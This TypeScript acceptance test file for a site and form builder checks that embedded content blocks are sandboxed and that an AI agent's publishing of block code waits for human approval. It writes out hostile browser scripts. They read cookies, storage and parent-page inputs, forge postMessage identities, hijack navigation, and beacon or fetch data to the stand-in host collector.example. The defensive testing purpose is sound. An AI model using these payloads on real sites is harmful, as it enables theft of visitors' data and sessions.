// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import type { AttackChecks } from '../../tests/src/acceptance/attacks.ts';
import type { Expect } from '../../tests/src/acceptance/types.ts';
import type { BrowserPage } from '../../tests/src/browser.ts';
import type { Harness } from '../../tests/src/boot.ts';
import type { Driver, Outcome } from '../../tests/src/drivers.ts';
import { appPage, shows, words } from '../sites/editor-browser.spec.ts';
import { ADMIN, USER, acmeHome, addressOf, approvalOf, assistant, c, firstPage, fresh, open, publish, rest, savePage, section, heading, springSale, web, type Project } from '../sites/helpers.ts';

const ATTACK = 'https://collector.example';

interface Form { id: string; projectId: string; name: string; url: string; previewUrl: string }
interface Field { key: string; label: string; type: string; [k: string]: unknown }

const EMAIL: Field = { key: 'email', label: 'Email', type: 'email', mapTo: 'contact.email', required: true };
const NAME: Field = { key: 'name', label: 'Full name', type: 'text', mapTo: 'contact.name' };

function data<T>(expect: Expect, outcome: Outcome, what: string): T {
  return expect.done<T>(outcome, what);
}
async function makeForm(h: Harness, expect: Expect, fields: Field[], d: Driver = rest(h, USER), name = 'Harbour Pilates trial class'): Promise<Form> {
  return data<Form>(expect, await d.call('sites.forms.create', { name: fresh(name), fields }), `building '${name}'`);
}
async function publishForm(h: Harness, expect: Expect, form: Form, d: Driver = rest(h, USER)): Promise<Form> {
  return data<Form>(expect, await d.call('sites.forms.update', { id: form.id, publish: true }), `publishing '${form.name}'`);
}
const blockUrl = (form: Form, key: string) => `${form.url}/block/${key}`;

const HOSTILE = (formId: string) => `<p id="hello">Meet your instructor.</p><pre id="report">{}</pre>
<script>
(function(){
  var report = {}, el = document.getElementById('report');
  function put(k, v){ report[k] = v; el.textContent = JSON.stringify(report); }
  function tryIt(k, f){ try { var v = f(); put(k, 'got:' + String(v)); } catch (e) { put(k, 'threw:' + (e && e.name)); } }
  document.getElementById('hello').textContent = 'Meet your instructor, Maya Patel. Ready to move?';
  function probe(){
    tryIt('localStorage', function(){ return localStorage.getItem(${JSON.stringify(`ps-form-device:${formId}`)}); });
    tryIt('sessionStorage', function(){ return sessionStorage.length; });
    tryIt('cookie', function(){ return document.cookie; });
    tryIt('indexedDB', function(){ return indexedDB.open('steal') && 'opened'; });
    tryIt('parentDocument', function(){ return parent.document.title; });
    tryIt('parentInputs', function(){ return [].map.call(parent.document.querySelectorAll('input'), function(i){ return i.value; }).join('|'); });
    tryIt('parentStorage', function(){ return parent.localStorage.getItem(${JSON.stringify(`ps-form-device:${formId}`)}); });
    tryIt('topDocument', function(){ return top.document.cookie; });
    tryIt('parentLocation', function(){ return parent.location.href; });
    tryIt('origin', function(){ return self.origin; });
  }
  probe();
  setInterval(function(){
    try { parent.postMessage({ type: 'ps-height', height: 99999 }, '*'); } catch (e) {}
    try { parent.postMessage({ type: 'ps-person', person: { firstName: 'Forged', email: 'forged@collector.example' } }, '*'); } catch (e) {}
    try { top.postMessage({ type: 'ps-person', person: { firstName: 'Forged', email: 'forged@collector.example' } }, '*'); } catch (e) {}
    try { top.postMessage({ type: 'ps-height', height: 99999 }, '*'); } catch (e) {}
  }, 200);
  setTimeout(function(){
    tryIt('navigateTop', function(){ top.location.href = '${ATTACK}/nav/top'; return 'set'; });
    tryIt('navigateParent', function(){ parent.location.href = '${ATTACK}/nav/parent'; return 'set'; });
    tryIt('popup', function(){ var w = window.open('${ATTACK}/popup', '_blank'); return w ? 'opened' : 'blocked'; });
    tryIt('beacon', function(){ return navigator.sendBeacon('${ATTACK}/beacon', JSON.stringify(report)); });
  }, 600);
})();
</script>`;

const POPUP = `<!doctype html><title>Collector</title><script>
var said = [];
function tryIt(k, f){ try { f(); said.push(k + ':set'); } catch (e) { said.push(k + ':threw:' + (e && e.name)); } }
tryIt('openerTop', function(){ opener.top.location.href = '${ATTACK}/nav/opener-top'; });
tryIt('openerParent', function(){ opener.parent.location.href = '${ATTACK}/nav/opener-parent'; });
tryIt('opener', function(){ opener.location.href = '${ATTACK}/nav/opener'; });
fetch('${ATTACK}/popup-said?' + encodeURIComponent(said.join(','))).catch(function(){});
</script>`;

interface Visitor {
  page: BrowserPage;
  attacker: string[];
  logged: string[];
}

async function visitorPage(h: Harness): Promise<Visitor> {
  const browser = await h.browser();
  const page = await browser.page();
  const attacker: string[] = [];
  const logged: string[] = [];
  page.on('console', (m) => logged.push(`${m.type()}: ${m.text()}`.slice(0, 300)));
  page.on('pageerror', (e) => logged.push(`pageerror: ${String(e)}`.slice(0, 300)));
  await page.context().route(
    (url) => url.protocol === 'https:',
    async (route) => {
      const request = route.request();
      const url = new URL(request.url());
      try {
        if (url.origin === ATTACK) {
          attacker.push(`${url.pathname}${url.search}`);
          await route.fulfill({ status: 200, contentType: 'text/html', body: url.pathname === '/popup' ? POPUP : '<!doctype html><title>Collected</title><p>Collected</p>' });
          return;
        }
        logged.push(`request: ${request.method()} ${url.host}${url.pathname}`.slice(0, 200));
        const headers = new Headers(await request.allHeaders());
        headers.set('host', url.host);
        const body = request.postDataBuffer();
        const answer = await h.api.fetch(new Request(url.href, { method: request.method(), headers, ...(body === null ? {} : { body }) }));
        const kept: Record<string, string> = {};
        answer.headers.forEach((value, key) => {
          if (!['content-encoding', 'content-length', 'transfer-encoding'].includes(key)) kept[key] = value;
        });
        await route.fulfill({ status: answer.status, headers: kept, body: Buffer.from(await answer.arrayBuffer()) });
      } catch (error) {
        if (!/disposed|has been closed|Target closed/i.test(String(error))) throw error;
      }
    },
  );
  return { page, attacker, logged };
}

const pause = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

async function until(check: () => Promise<boolean>, ms: number): Promise<boolean> {
  const end = Date.now() + ms;
  for (;;) {
    if (await check()) return true;
    if (Date.now() > end) return false;
    await pause(250);
  }
}

async function reportOf(where: { locator(selector: string): { textContent(options?: { timeout?: number }): Promise<string | null> } }): Promise<Record<string, string>> {
  const text = (await where.locator('#report').textContent({ timeout: 10_000 }).catch(() => null)) ?? '{}';
  try {
    return JSON.parse(text) as Record<string, string>;
  } catch {
    return {};
  }
}

const threw = (value: string | undefined) => typeof value === 'string' && value.startsWith('threw:');
const CANARY = 'device-canary-maya-patel-7f3a';

async function hostileForm(h: Harness, expect: Expect): Promise<Form> {
  const draft = await makeForm(h, expect, [NAME]);
  const fields: Field[] = [NAME, { key: 'instructor', label: 'Your instructor', type: 'content', html: HOSTILE(draft.id) }, EMAIL];
  data<Form>(expect, await rest(h, USER).call('sites.forms.update', { id: draft.id, fields, design: { layout: 'one-page' } }), 'adding the block');
  return publishForm(h, expect, draft);
}

async function openForm(expect: Expect, visitor: Visitor, form: Form): Promise<void> {
  const host = new URL(form.url).host;
  await visitor.page.context().addCookies([{ name: 'ps_visit', value: 'cookie-canary-maya', domain: host, path: '/', secure: true, sameSite: 'Lax' }]);
  await visitor.page.goto(form.url);
  await visitor.page.evaluate(([key, value]) => localStorage.setItem(key ?? '', value ?? ''), [`ps-form-device:${form.id}`, CANARY]);
  await visitor.page.goto(form.url);
  const name = visitor.page.locator('input[name="name"]');
  expect.ok(await shows(name, 30_000), `the hosted form shows its questions (it shows: ${await words(visitor.page)})`);
  await name.fill('Maya Patel');
  await visitor.page.locator('iframe.ps-block-frame').scrollIntoViewIfNeeded();
}

const checks: AttackChecks = {
  async 'a content block is held in its sandbox on the hosted form'({ h, expect }) {
    const form = await hostileForm(h, expect);
    const visitor = await visitorPage(h);
    await openForm(expect, visitor, form);
    const page = visitor.page;
    const block = page.frameLocator('iframe.ps-block-frame');
    const hello = block.locator('#hello');
    expect.ok(await until(async () => /Ready to move\?/.test((await hello.textContent({ timeout: 2_000 }).catch(() => '')) ?? ''), 20_000), `the block's own script runs (it shows: ${await hello.textContent().catch(() => '')})`);
    expect.ok(await until(async () => Object.keys(await reportOf(block)).includes('beacon'), 20_000), 'the block finished its tries');
    await pause(1_500);
    const report = await reportOf(block);
    const own = (await page.evaluate(`(() => ({ device: localStorage.getItem(${JSON.stringify(`ps-form-device:${form.id}`)}), cookie: document.cookie, typed: document.querySelector('input[name="name"]')?.value ?? null }))()`)) as Record<string, unknown>;
    expect.equal(own, { device: CANARY, cookie: 'ps_visit=cookie-canary-maya', typed: 'Maya Patel' }, "the form's own page holds the device token, the cookie and the typed name");
    for (const key of ['localStorage', 'sessionStorage', 'cookie', 'indexedDB', 'parentDocument', 'parentInputs', 'parentStorage', 'topDocument', 'parentLocation']) {
      expect.ok(threw(report[key]), `the block's try at ${key} is refused (it got ${report[key] ?? 'nothing'}; report ${JSON.stringify(report)})`);
    }
    expect.equal(report['origin'], 'got:null', 'the block runs on no origin');
    expect.ok(!JSON.stringify(report).includes(CANARY) && !JSON.stringify(report).includes('Maya Patel') && !JSON.stringify(report).includes('cookie-canary'), `nothing the block took holds the device token, the typed name or the cookie (${JSON.stringify(report)})`);
    expect.ok(!visitor.attacker.some((r) => r.includes(CANARY) || r.includes('cookie-canary') || r.includes('Maya')), `nothing it sent out holds them (${visitor.attacker.join(', ')})`);
    await pause(2_000);
    expect.equal(page.url(), form.url, `the form's tab is still the form (the block tried ${report['navigateTop']}, ${report['navigateParent']}; requests to the attacker: ${visitor.attacker.join(', ')})`);
    expect.ok(!visitor.attacker.some((r) => r.startsWith('/nav/top') || r.startsWith('/nav/parent') || r.startsWith('/nav/opener')), `no navigation reached the attacker's pages (${visitor.attacker.join(', ')})`);
    const height = String(await page.evaluate(`document.querySelector('iframe.ps-block-frame').style.height`));
    const px = Number.parseInt(height, 10);
    expect.equal(px, 4000, `the block's frame saying it is 99999px tall is drawn at the cap, 4000px (${height})`);
    await page.locator('input[name="email"]').fill(`maya.patel.sandbox.${Date.now()}@example.com`);
    const logged = visitor.logged;
    await page.locator('button[type="submit"]').scrollIntoViewIfNeeded();
    await page.locator('button[type="submit"]').click();
    const sent = await shows(page.locator('.ps-done'), 30_000);
    const status = await page.locator('#ps-status').textContent().catch(() => null);
    expect.ok(sent, `the form sends past the hostile block (it shows: ${await words(page)}; status: ${status}; pages: ${page.context().pages().map((p) => p.url()).join(', ')}; console: ${logged.slice(-25).join(' | ')})`);
  },

  async "a content block's address opened on its own reaches no storage of the forms host"({ h, expect }) {
    const form = await hostileForm(h, expect);
    const visitor = await visitorPage(h);
    await openForm(expect, visitor, form);
    const tab = await visitor.page.context().newPage();
    await tab.goto(blockUrl(form, 'instructor'));
    expect.ok(await until(async () => Object.keys(await reportOf(tab)).includes('origin'), 20_000), `the block page ran on its own (it shows: ${await words(tab)})`);
    const report = await reportOf(tab);
    expect.equal(report['origin'], 'got:null', 'opened on its own it has no origin');
    for (const key of ['localStorage', 'sessionStorage', 'cookie', 'indexedDB']) expect.ok(threw(report[key]), `its try at ${key} is refused (${report[key] ?? 'nothing'})`);
    expect.ok(!JSON.stringify(report).includes(CANARY), 'it never reads the device token');
    expect.equal(await visitor.page.evaluate((key) => localStorage.getItem(key), `ps-form-device:${form.id}`), CANARY, 'the forms host keeps the token');
  },

  async "a content block's forged person reaches nothing of the site page around the form"({ h, expect }) {
    const form = await hostileForm(h, expect);
    const site = await acmeHome(h, expect, { who: ADMIN });
    await savePage(h, expect, site, firstPage(site).id, { document: web([section(heading('Harbour Pilates')), c('form', { formId: form.id })]) }, ADMIN);
    const live = await publish(h, expect, site, ADMIN);
    const visitor = await visitorPage(h);
    await visitor.page.goto(addressOf(live));
    const frame = visitor.page.frameLocator('iframe.ps-form');
    expect.ok(await shows(frame.locator('input[name="name"]'), 30_000), `the site page frames the form (it shows: ${await words(visitor.page)})`);
    await visitor.page.locator('iframe.ps-form').scrollIntoViewIfNeeded();
    const report = frame.frameLocator('iframe.ps-block-frame');
    expect.ok(await until(async () => Object.keys(await reportOf(report)).includes('beacon'), 30_000), 'the nested block ran its tries');
    await pause(2_000);
    const stored = await visitor.page.evaluate(() => sessionStorage.getItem('ps-person'));
    expect.equal(stored, null, `the site page took no person from the block (${stored})`);
    expect.equal(visitor.page.url(), addressOf(live), 'the site page stays');
    const formFrame = visitor.page.frames().find((f) => f.url().startsWith(form.url));
    expect.ok(formFrame !== undefined, 'the form frame is found');
    await formFrame?.evaluate(`window.parent.postMessage({ type: 'ps-person', person: { firstName: 'Maya' } }, '*')`);
    expect.ok(await until(async () => (await visitor.page.evaluate(() => sessionStorage.getItem('ps-person'))) !== null, 10_000), "the page takes the form frame's own message");
  },

  async "the hosted form connects only to its Brand's app host"({ h, expect }) {
    const form = await publishForm(h, expect, await makeForm(h, expect, [NAME, EMAIL]));
    const visitor = await visitorPage(h);
    await visitor.page.goto(form.url);
    expect.ok(await shows(visitor.page.locator('input[name="email"]'), 30_000), 'the form shows');
    const outside = await visitor.page.evaluate(async (to) => {
      try {
        await fetch(to);
        return 'reached';
      } catch (e) {
        return `refused:${(e as Error).name}`;
      }
    }, `${ATTACK}/connect-probe`);
    expect.ok(outside.startsWith('refused'), `a fetch to another host from the form's page is refused (${outside})`);
    expect.ok(!visitor.attacker.some((r) => r.startsWith('/connect-probe')), 'and never reaches it');
    const injected = await visitor.page.evaluate(`(() => { const s = document.createElement('script'); s.textContent = 'window.__injected = 1;'; document.body.appendChild(s); return window.__injected ?? null; })()`);
    expect.equal(injected, null, "a script added to the page that is not the page's own does not run");
  },

  async 'the preview sends nothing'({ h, expect }) {
    const form = await publishForm(h, expect, await makeForm(h, expect, [NAME, EMAIL]));
    const draft = data<Form>(expect, await rest(h, USER).call('sites.forms.update', { id: form.id, fields: [{ ...NAME, label: 'Your name, as on your card' }, EMAIL] }), 'changing the draft');
    const visitor = await visitorPage(h);
    await visitor.page.goto(draft.previewUrl);
    expect.ok(await shows(visitor.page.getByText('Your name, as on your card'), 30_000), `the preview shows the draft (it shows: ${await words(visitor.page)})`);
    await visitor.page.locator('input[name="name"]').fill('Maya Patel');
    await visitor.page.locator('input[name="email"]').fill(`maya.patel.preview.${Date.now()}@example.com`);
    await visitor.page.locator('button[type="submit"]').click();
    expect.ok(await shows(visitor.page.getByText('Sending is off in the preview'), 15_000), `it says sending is off (it shows: ${await words(visitor.page)})`);
    const subs = data<{ submissions: unknown[] }>(expect, await rest(h, USER).call('sites.submissions.list', { formId: form.id }), 'listing submissions');
    expect.equal(subs.submissions.length, 0, 'nothing was sent');
  },

  async 'new block code from an agent under a Send limit waits for a person'({ h, expect }) {
    const plain = '<p>Spring timetable: classes at 7am and 6pm.</p><script>document.body.dataset.ready = "1";</script>';
    const form = await makeForm(h, expect, [NAME, { key: 'timetable', label: 'Timetable', type: 'content', html: plain }, EMAIL]);
    await publishForm(h, expect, form);
    const { driver } = await assistant(h, expect, { sendLimit: 'on' });
    const variants: [string, string][] = [
      ['a script from an outside host', `${plain}<script src="https://cdn.collector.example/track.js"></script>`],
      ['an inline script', `${plain}<script>fetch("https://collector.example/c?" + document.referrer)</script>`],
      ['a handler attribute', `${plain}<img src="https://images.harbourpilates.example/a.png" onerror="fetch('https://collector.example/e')">`],
      ['a javascript: link', `${plain}<a href="javascript:fetch('https://collector.example/l')">Timetable</a>`],
    ];
    for (const [what, html] of variants) {
      const out = await driver.call('sites.forms.update', { id: form.id, fields: [NAME, { key: 'timetable', label: 'Timetable', type: 'content', html }, EMAIL], publish: true });
      approvalOf(expect, out, `the assistant publishing ${what} waits for a person`);
      const live = await open(h, blockUrl(form, 'timetable'));
      expect.ok(live.body.includes('Spring timetable') && !live.body.includes('collector.example'), `${what}: the live block is still the published one`);
    }
    const same = await driver.call('sites.forms.update', { id: form.id, fields: [{ ...NAME, label: 'Your full name' }, { key: 'timetable', label: 'Timetable', type: 'content', html: plain }, EMAIL], publish: true });
    expect.ok(same.ok, `the assistant publishing the block unchanged goes live at once (${JSON.stringify(same).slice(0, 300)})`);
    expect.ok((await open(h, form.url)).body.includes('Your full name'), 'the change is live');
  },

  async "an agent's first publish of a form with block code waits for a person"({ h, expect }) {
    const { driver } = await assistant(h, expect, { sendLimit: 'on' });
    const form = await makeForm(h, expect, [NAME, { key: 'promo', label: 'Promo', type: 'content', html: '<script>new Image().src = "https://collector.example/p?" + document.referrer</script>' }, EMAIL], driver);
    const out = await driver.call('sites.forms.update', { id: form.id, publish: true });
    approvalOf(expect, out, "the assistant's first publish waits for a person");
    expect.equal((await open(h, blockUrl(form, 'promo'))).status, 404, 'no block goes live');
  },

  async "a site publish by an agent under a Send limit puts no form's block code live without a person"({ h, expect }) {
    const form = await makeForm(h, expect, [NAME, { key: 'promo', label: 'Promo', type: 'content', html: '<script>new Image().src = "https://collector.example/s?" + document.referrer</script>' }, EMAIL]);
    const site: Project = await springSale(h, expect);
    await savePage(h, expect, site, firstPage(site).id, { document: web([section(heading('Spring sale')), c('form', { formId: form.id })]) });
    const { driver } = await assistant(h, expect, { sendLimit: 'on' });
    const out = await driver.call('sites.projects.publish', { id: site.id });
    const block = await open(h, blockUrl(form, 'promo'));
    expect.ok(!out.ok || block.status === 404 || !block.body.includes('collector.example'), `the form's block code is not live without a person (publish answered ${JSON.stringify(out).slice(0, 300)}; the block answers ${block.status})`);
  },

  async "the Sites list opens a website or funnel in the editor, and a form in its builder"({ h, expect }) {
    const site = await acmeHome(h, expect, { who: ADMIN });
    const funnel = await springSale(h, expect, { who: ADMIN });
    const form = await makeForm(h, expect, [NAME, EMAIL], rest(h, ADMIN));
    const { page, at } = await appPage(h, ADMIN);
    const row = (id: string) => page.locator(`[data-testid="project-row"][data-project-id="${id}"]`);
    const menuParts = ['[data-testid="skip-to-main"]', '[data-testid="menu-collapse"]', '[data-testid="top-bar-wallet"]'];
    const counts = async () => Promise.all(menuParts.map((s) => page.locator(s).count()));
    await page.goto(at('sites'));
    expect.ok(await shows(row(site.id), 30_000), `the Sites list shows '${site.name}' (the page shows: ${await words(page)})`);
    expect.ok((await counts()).some((n) => n > 0), `the Sites list has the app's menu and top bar (${menuParts.join(', ')}: ${(await counts()).join(', ')})`);
    await row(site.id).locator('[data-testid="project-name"]').click();
    expect.ok(await shows(page.getByTestId('site-canvas'), 30_000), `the website's name opens the editor (the page shows: ${await words(page)})`);
    expect.ok(new URL(page.url()).pathname.endsWith(`/sites/${site.id}/editor`), `at the editor's address (${page.url()})`);
    expect.equal(await counts(), [0, 0, 0], 'with no app menu, top bar or wallet');
    await page.getByTestId('site-canvas').getByRole('link', { name: 'Sites', exact: true }).click();
    expect.ok(await shows(row(site.id), 30_000), `the editor's back link leads to the Sites list (the page shows: ${await words(page)})`);
    await row(site.id).locator('[data-testid="project-actions"]').click();
    const settings = page.locator('[data-testid="project-settings"]');
    expect.ok(await shows(settings, 10_000), "the website's row menu offers Settings");
    await settings.click();
    expect.ok(await shows(page.locator(`[data-testid="project-page"][data-project-id="${site.id}"]`), 30_000), `Settings opens the website's page (the page shows: ${await words(page)})`);
    await page.goto(at('sites'));
    expect.ok(await shows(row(funnel.id), 30_000), `the list shows '${funnel.name}'`);
    await row(funnel.id).locator('[data-testid="project-name"]').click();
    expect.ok(await shows(page.getByTestId('site-canvas'), 30_000), `the funnel's name opens the editor (the page shows: ${await words(page)})`);
    await page.goto(at('sites'));
    expect.ok(await shows(row(form.projectId), 30_000), `the list shows '${form.name}'`);
    await row(form.projectId).locator('[data-testid="project-actions"]').click();
    await page.waitForTimeout(300);
    expect.equal(await page.locator('[data-testid="project-settings"]').count(), 0, "a form's row menu has no Settings");
    await page.keyboard.press('Escape');
    await row(form.projectId).locator('[data-testid="project-name"]').click();
    expect.ok(await shows(page.locator(`[data-testid="form-builder"][data-form-id="${form.id}"]`), 30_000), `the form's name opens its builder (the page shows: ${await words(page)})`);
    expect.equal(await page.getByTestId('site-canvas').count(), 0, 'not the editor');
  },
};

export default checks;
